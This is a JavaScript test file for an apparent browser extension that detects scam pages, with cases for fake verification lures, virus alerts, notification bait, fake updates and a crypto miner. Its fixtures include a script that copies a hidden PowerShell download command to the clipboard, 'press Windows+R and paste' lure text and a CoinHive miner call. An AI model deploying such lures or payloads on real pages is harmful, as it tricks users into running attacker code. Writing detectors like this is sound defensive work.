import { test } from 'node:test';
import assert from 'node:assert/strict';
import { analizarPagina } from '../../ext/src/analizar.js';
import { datos } from './datos.js';

const analizar = (extra) => analizarPagina({ url: 'https://pagina-de-ejemplo.com/', ...extra }, datos);
const ids = (extra) => analizar(extra).senales.map((s) => s.id);
const relleno = 'contenido de un artículo largo sobre seguridad informática. '.repeat(200);

const VERIFICACION = 'Verificación humana: demuestra que no eres un robot. Presiona la tecla Windows + R, luego Ctrl + V y Enter.';
const COMANDO = 'navigator.clipboard.writeText("powershell -w hidden -c iwr ejemplo.invalid")';

test('pedir que se pegue un comando para "verificar" es riesgo alto', () => {
  const r = analizar({ texto: VERIFICACION, scripts: [COMANDO] });
  assert.deepEqual(r.senales.map((s) => s.id), ['pegar-comando']);
  assert.equal(r.nivel.id, 'alto');
  assert.equal(r.solidez, 'solida');
  assert.match(r.senales[0].evidencia.fragmento, /^powershell/);
  assert.deepEqual(ids({ texto: 'Verify you are human. Press Windows key + R, then press CTRL + V and Enter.' }), ['pegar-comando']);
  assert.deepEqual(ids({ texto: 'To fix this error, open PowerShell and paste the command.', scripts: [COMANDO] }), ['pegar-comando']);
});

test('una guía de instalación o un artículo sobre el engaño no lo disparan', () => {
  assert.deepEqual(ids({ texto: 'Instalación: abre PowerShell y pega el comando.', scripts: [COMANDO] }), []);
  assert.deepEqual(ids({ texto: `${relleno} ${VERIFICACION}` }), []);
  assert.deepEqual(ids({ texto: 'Atajos: Windows + R abre Ejecutar.' }), []);
});

test('una falsa alerta de virus necesita la alarma y la presión', () => {
  assert.deepEqual(ids({ texto: 'Tu computadora está infectada. Llama ahora al soporte: +1 (888) 555-0100.' }), ['falsa-alerta-de-virus']);
  assert.deepEqual(ids({ texto: 'Windows Defender Security Alert. Do not close this page.' }), ['falsa-alerta-de-virus']);
  assert.deepEqual(ids({ texto: 'Cómo saber si tu computadora está infectada y qué hacer.' }), []);
  assert.deepEqual(ids({ texto: `${relleno} Tu equipo está infectado. No cierres esta página.` }), []);
});

test('pedir "Permitir" para continuar es un cebo; hablar de permisos no', () => {
  assert.deepEqual(ids({ texto: 'Haz clic en "Permitir" para continuar' }), ['cebo-de-notificaciones']);
  assert.deepEqual(ids({ texto: 'Click Allow to verify that you are not a robot' }), ['cebo-de-notificaciones']);
  assert.deepEqual(ids({ texto: 'Puedes permitir o bloquear notificaciones desde la configuración.' }), []);
});

test('una actualización del navegador ofrecida con un archivo es sospechosa', () => {
  const texto = 'Tu navegador está desactualizado. Descarga la nueva versión.';
  const enlaces = [{ texto: 'Actualizar', href: 'https://pagina-de-ejemplo.com/Actualizacion.zip' }];
  assert.deepEqual(ids({ texto, enlaces }), ['falsa-actualizacion']);
  assert.deepEqual(ids({ texto }), []);
});

test('un minero escrito en la página se detecta', () => {
  assert.deepEqual(ids({ scripts: ['var m = new CoinHive.Anonymous("abc"); m.start();'] }), ['minero-de-criptomonedas']);
  assert.deepEqual(ids({ scripts: ['const coin = new Coin(); coin.flip();'] }), []);
});
